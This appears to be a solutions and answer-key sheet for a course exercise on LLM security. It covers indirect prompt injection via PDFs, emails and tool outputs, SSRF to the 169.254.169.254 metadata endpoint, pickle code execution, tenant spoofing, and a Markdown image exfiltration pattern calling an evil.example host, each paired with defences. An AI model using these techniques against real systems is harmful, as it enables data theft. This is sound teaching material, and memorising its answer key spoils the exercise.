# 01 - LLM Security & Responsible AI: Solutions

Runnable reference solutions for Part B are in [solutions_code.py](solutions_code.py) (`python3 solutions_code.py`).

## Part A: Concepts
1. **Direct vs indirect injection:** Direct comes from the user's prompt; indirect is hidden inside external data (PDFs, emails, web pages, tool outputs) that the model reads.
2. **Insecure output handling:** The LLM is untrusted input; passing its string to `shell=True` or raw SQL allows command/SQL injection.
3. **SSRF:** An attacker tricks a server-side fetch tool into querying internal services (`localhost`, `10.0.0.0/8`, `169.254.169.254` cloud metadata, `file://`). Block non-`https` and private/loopback/link-local IPs.
4. **Pickle vs safetensors:** `.pkl`/`.pt` executes arbitrary Python `__reduce__` code on `pickle.load()`; `.safetensors` stores pure tensor data only.
5. **Erasure in vector DB/cache:** Deleted user data remains retrievable in vector chunks and semantic caches unless purged there too.

## Part B: Coding & Defensive Checks
See [solutions_code.py](solutions_code.py).

## Part C: Debug these
1. **IDOR / Tenant spoofing:** Any user can pass `"tenant_id": "victim"` in the JSON body. Derive `tenant_id` strictly from the verified auth token on the server.
2. **SSRF to cloud metadata:** Missing URL scheme/IP validation allowed the agent to read IAM credentials from `169.254.169.254`.
3. **Markdown image exfiltration:** The browser auto-fetches `![x](https://evil.example/...)`, leaking query params. Sanitize/block untrusted external image URLs in rendered Markdown.

## Part D: Design
- **Spoofing:** API keys/OIDC -> server-derived `tenant_id`.
- **Tampering:** Escaped delimiters, schema validation, read-only DB roles.
- **Info Disclosure:** Retrieval ACL pre-filter, PII redaction in logs/ingest, no secrets in prompts.
- **DoS (Wallet):** Rate limits, `max_tokens`, `max_steps`, per-tenant spend caps.
- **Elevation of Privilege:** Allowlisted tools + per-role auth + human approval for writes.

## Part E: Quick quiz
1. `safetensors`.
2. `169.254.169.254`.
3. Verified server auth context (JWT/API key).
4. `gitleaks` and `Trivy`.
5. Denial of wallet.
